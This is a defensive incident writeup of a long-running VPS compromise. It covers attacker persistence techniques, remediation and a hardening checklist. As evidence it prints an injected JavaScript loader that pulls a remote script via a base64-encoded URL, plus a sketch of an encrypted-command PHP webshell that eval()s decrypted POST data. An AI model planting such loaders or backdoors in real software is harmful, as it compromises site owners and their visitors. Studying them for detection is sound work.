# Anatomy of a Year-Long VPS Compromise

A writeup of a real intrusion found on a shared hosting VPS (CloudPanel + several unrelated websites), starting from a
one-line bug report and ending with an active, kernel-thread-disguised rootkit phoning home over Cloudflare. Shared so
others running similar setups know what to look for.

## TL;DR

- A single injected `<script>` tag on one site led to discovering a **~1-year-old** server compromise.
- The attacker had persistent admin-panel access, used it to mass-deploy webshells across unrelated sites, then
  escalated to an OS-level implant that disguised its processes as kernel threads (`kworker`, `ksoftirqd`, `oom_reaper`,
  etc.) and phoned home through Cloudflare IPs.
- No single "smoking gun" CVE was found. The likely root cause was a compromised hosting-panel account with panel-wide
  privileges, not a bug in any one website.
- Full remediation was done live, without downtime, and a lightweight recurring audit script (included below) was left
  running to catch a repeat.

## Background

The server: a Linux VPS running [CloudPanel](https://www.cloudpanel.io/) (a hosting control panel), hosting several
unrelated websites for different projects/clients — a mix of PHP, Python, and Node.js apps, some maintained, some old
side projects nobody had looked at in years.

What happened, in plain terms: an attacker got into the hosting panel at some point roughly a year before this was
found, and quietly kept that access. Over that year they used it to plant a handful of very well-hidden backdoors, then
later used the same access to spray cheap, generic webshells across every site on the box. On top of that, at least one
of the older sites turned out to have been separately broken into by two or three *other*, unrelated attackers over the
years — this VPS wasn't a single clean break-in, it was a slow accumulation of neglect plus one serious, patient
intruder.

**Who this is for:** anyone running their own VPS or a shared hosting panel (CloudPanel or otherwise) for personal
projects, side businesses, or a few clients — especially if some of those sites are old and not actively maintained.
Nothing here needed a sophisticated exploit; persistence and neglect were enough. If you'd recognize "I haven't logged
into that one site's admin panel in over a year," this is written for you.

It started with an unrelated question: why wasn't a small app's live-update connection reconnecting after a phone/laptop
woke from sleep? Investigating that led to noticing an **uncommitted change already sitting on the server** that wasn't
in version control:

```js
const u = atob("aHR0cHM6Ly9...");   // base64 for a remote URL
const s = document.createElement("script");
s.src = u;
document.head.appendChild(s);
```

A malicious script tag, appended directly to a production file, loading a remote payload from an attacker-controlled
domain. That one find turned into a full incident investigation.

## Timeline

Working backwards from filesystem metadata (`stat`'s birth/change times, not just mtime — the attacker faked mtimes but
couldn't hide the rest), a clear timeline emerged:

| When                | What happened                                                                                                                                                                                                                                                                                                                                                |
|---------------------|--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| **Day 0**           | An RSA-encrypted PHP webshell is planted, disguised as a stock file inside the bundled phpMyAdmin install. A second, unrelated-looking binary (disguised as a log utility) is dropped in `/usr/local/sbin`. Both are set immutable (`chattr +i`) about a week later.                                                                                         |
| **~6 weeks later**  | A rogue **Admin** account appears in the hosting panel.                                                                                                                                                                                                                                                                                                      |
| **~9 months later** | Two more rogue Admin accounts appear, each paired with an empty, otherwise-unused system user created the same day.                                                                                                                                                                                                                                          |
| **+2 weeks**        | A full OS-level persistence kit is deployed: two "libraries" that are actually standalone executables under fake names, a `systemd` **generator** (runs at every boot, before almost anything else), a disguised "telemetry" timer, and a **udev rule** that relaunches the payload on ordinary device events. Everything timestomped to the same fake date. |
| **+10 days**        | A background service account is given a real shell, added to `sudo`, and SSH password login is switched on — a self-contained script does all three in one shot, plus opens a firewall port for the "real" SSH service that wasn't otherwise in use.                                                                                                         |
| **+2 weeks**        | An identical webshell is dropped **simultaneously** (same minute) across ~7 completely unrelated site directories, plus the panel's own folder. That simultaneity is the tell: no single hacked website can write into a dozen other unrelated home directories at once — only something with control of the panel itself can.                               |
| **+11 days**        | The original bug report — the injected script tag — is found, and the investigation begins.                                                                                                                                                                                                                                                                  |

## What the attacker actually did (techniques)

**1. Persistent hosting-panel access, used as the delivery mechanism.**
Instead of hacking each site individually, the attacker maintained admin-level access to the panel and used its own
site/file-management machinery to push identical malware to every site at once. This is why unrelated sites, owned by
different local users, got infected in the same 60-second window.

**2. A backdoor disguised as a legitimate config file, with encrypted commands.**

```php
<?php
define('PUBKEY', <<<KEY
-----BEGIN PUBLIC KEY-----
...
-----END PUBLIC KEY-----
KEY);
// decrypt $_POST['SomeInnocuousParamName'] with the embedded public key, then eval() it
```

Only someone holding the matching *private* key could send it a valid command — so even if another attacker (or a
researcher) found the file, they couldn't use it. The POST parameter name was chosen to look exactly like ordinary
application traffic.

**3. Processes disguised as kernel threads.**
Real Linux kernel worker threads (`kworker/N:N`, `ksoftirqd/N`, `oom_reaper`, `watchdog/N`, ...)
show up in `ps` wrapped in brackets, are parented by PID 2, and have no backing executable file or open sockets. The
implant spawned *user-space* processes with the exact same names but a real backing binary and a real network socket —
invisible to a casual glance at `ps aux`, but caught by checking:

```bash
# a genuine kernel thread has PPid=2 and no /proc/<pid>/exe target;
# anything using these names with a real exe and PPid=1 is an impostor
awk '/^PPid:/{print $2}' /proc/<pid>/status
readlink -f /proc/<pid>/exe
```

These impostor processes had outbound connections to Cloudflare IP ranges — a common way to hide command-and-control
traffic behind a legitimate CDN's IP space.

**4. `systemd` generator + `udev` rule as a resurrection mechanism.**
A `systemd` generator runs at every single boot, before most services start. Here it existed purely to guarantee the
implant survived a reboot. Separately, a udev rule matched on ordinary events (a "random" device appearing, *any* block
device changing) and relaunched the payload as a detached, protected background process — meaning routine disk activity
alone could bring it back. A disguised "telemetry" timer, harmless-looking in isolation (it only ran a common one-line
device command), existed purely to *trigger* that udev rule once a day as a backstop.

**5. Timestomping + the immutable flag.**
Every implant file had its modify-time set to the exact same fabricated date, so a casual `ls -la`
sort would bury them among genuinely old files. But the filesystem's separate "changed"/"created"
metadata (which the attacker didn't think to fake, or couldn't) told the real story. All of them were also flagged
immutable (`chattr +i`) — a persistence trick that survives even a `rm` by root unless the flag is explicitly cleared
first.

**6. A hidden backup copy of the implant.**
A full-filesystem sweep for files created on the confirmed "campaign dates" (rather than trusting any specific
directory) turned up a second, dormant copy of the master payload, stashed under an unrelated system path — insurance
against the primary copy being found and removed. This is the single most important lesson from the whole investigation:
**assume there's a backup of whatever you found, and search by timestamp across the whole disk, not just the directory
you found the first thing in.**

**7. One old, neglected site had been broken into by several unrelated attackers, not just one.**
The first cleanup pass fixed one broken page, restored one backdoored file, and moved on. A second, closer look at that
same site — a full directory listing instead of a targeted search — found it was saturated with malware: dozens of
backup copies of the same webshell dropped every few days over two weeks, a completely separate toolkit under a
different name with its own self-management script, a backdoor signed by yet another, unrelated group, and a live
hardcoded command-and-control URL in one file. Old, unmaintained sites accumulate infections the way an abandoned house
accumulates squatters — whoever finds the open door first moves in, and more than one group had. The fix wasn't
patching files one by one; it was archiving the whole thing, rebuilding clean from the last known-good source, and
carefully re-adding only the real content.

**8. Malware disguised as images, and a "security rule" that was actually a backdoor allowlist.**
Several files with `.jpg`/`.png`/`.gif` extensions were actually PHP scripts — `file <name>` (which checks real content,
not the extension) caught these immediately. Separately, one folder had an `.htaccess` rule that looked like a sensible
hardening measure ("deny execution of `.php` files here") followed by a second rule quietly *allowing* a specific list
of filenames — which were exactly the webshells found elsewhere on the box. A rule that first denies broadly then
allows specific names back is a red flag, not a safety net.

**9. When restoring real content from a backup, extension is not a reliable filter.**
While rebuilding the site above, real user-uploaded images were salvaged by filtering on file extension
(`*.jpg`, `*.png`, ...) — which silently skipped dozens of genuine photos saved under raw upload-artifact names with no
extension at all (a pre-existing bug in the site's own upload code, unrelated to the attack). The fix was checking every
file's actual content type before deciding what was real, not trusting the filename. This cut both ways: it recovered
real content that would've been lost, and it caught one more disguised backdoor hiding among the "no extension" files.

## Root cause

No specific software vulnerability was confirmed as the entry point — the panel's own access logging had been disabled
the entire time, and system login logs didn't go back nearly far enough. The best-supported theory is a compromised
admin-panel account (leaked/guessed credential, or a vulnerability in the panel itself that was never identified), which
was then used repeatedly over about a year. The hosting panel software was also several versions out of date at time of
discovery, which — while not proven to be the entry point — is a real contributing risk.

## Remediation (summary)

- Removed all rogue panel admin accounts and their paired empty system accounts.
- Killed every disguised process; removed the generator, timer, udev rule, and all implant binaries (after clearing the
  immutable flag on each).
- Reverted every OS-level change the attacker made: SSH password auth off, sudo membership cleaned up, firewall rules
  restricted to what's actually needed, root and panel passwords rotated.
- Re-enabled the panel's own access logging (this alone would have made the initial entry traceable).
- Updated the hosting panel to current.
- Restored/verified clean versions of every affected website's files — including a full rebuild of the one old site
  that turned out to be saturated with malware from multiple unrelated intrusions, with real user content carefully
  salvaged by checking actual file content rather than trusting filenames or extensions.
- Went back and swept every other site a second time using everything learned from the worst-affected one (full
  listings instead of targeted searches, checking real file content vs. extension, searching by known malware file
  sizes) — and found several more live webshells the first pass had missed.
- Removed unused packages and services (an old, no-longer-running container runtime's leftover data, an unused FTP
  server, various dual-use diagnostic tools) to shrink the attack surface — carefully, checking each removal wouldn't
  cascade into removing something load-bearing (`apt`'s dependency resolver will happily suggest removing your actual
  hosting panel if a package it depends on gets targeted — always dry-run first).
- Left a recurring lightweight audit running (see below) instead of just doing a one-time cleanup.

## Lessons / checklist for anyone running a similar setup

- **Enable your control panel's own access log.** If it's off by default, turn it on. It's the single log that would
  have made the initial entry point traceable here.
- **Never give a service/system account (`memcache`, `www-data`, etc.) a real shell or sudo.**
  Audit `getent group sudo` and every account's shell (`getent passwd`) periodically.
- **Turn off SSH password authentication** once key-based access works. It costs nothing and closes an entire attack
  class.
- **A file's `mtime` is not proof of its age.** Use `stat` and check `Birth`/`Change` time too — mtime is trivial to
  fake, the other two are much harder to.
- **`ps` output naming a process `kworker`/`ksoftirqd`/etc. is not proof it's a kernel thread.**
  Check `PPid` (real ones are 2) and `/proc/<pid>/exe` (real ones have none).
- **If you find one piece of malware, assume there's a hidden backup elsewhere on disk.** Search by the timestamps
  you've confirmed, across the whole filesystem, not just the directory you found the first artifact in.
- **Keep your control panel current.** Being multiple versions behind is a real, if unproven, contributing risk.
- **A firewall allow-list should be a short, explainable list.** If you don't recognize a rule (especially the standard
  SSH port, if you've moved to a custom one), that's a red flag.
- **Don't trust `apt autoremove`/`apt purge` output blindly on a control-panel host** — dependency chains can be
  surprising (a diagnostic tool you want gone might be an actual dependency of your panel software). Dry-run every
  removal first.
- **A targeted search is not a clean bill of health.** The worst-affected site looked "mostly fine" under a
  filename-based search; a full directory listing told a completely different story. If you find one piece of malware
  somewhere, do a full listing of that whole directory before moving on.
- **Check file content, not file extension or name**, both when hunting for malware (`file suspicious.jpg` costs
  nothing) and when restoring/salvaging real data from a backup (don't filter what to keep by extension alone).
- **Old, unmaintained sites are the highest-risk part of any multi-site server.** If you haven't logged into a site's
  admin or checked its files in a year, assume it's had visitors you don't know about.
- **A `.htaccess`/config rule that first restricts then carves out specific exceptions deserves a second look** —
  check whether those exceptions match anything you've already found elsewhere.

## The recurring audit script

`scripts/security-audit.sh` is a generalized version of the guard left running on the box (as a
`systemd` timer, every 30 minutes). It checks for the exact techniques described above: immutable files anywhere on
disk, unexpected `sudo` membership, disguised kernel-thread-named processes, and unowned SUID/SGID binaries — logging
results and optionally emailing you on any hit. It's deliberately simple (plain bash, no dependencies beyond standard
coreutils) so you can read every line of it before trusting it.

See [`IOCs.md`](IOCs.md) for a quick-reference list of indicators if you want to check your own box for anything
similar.
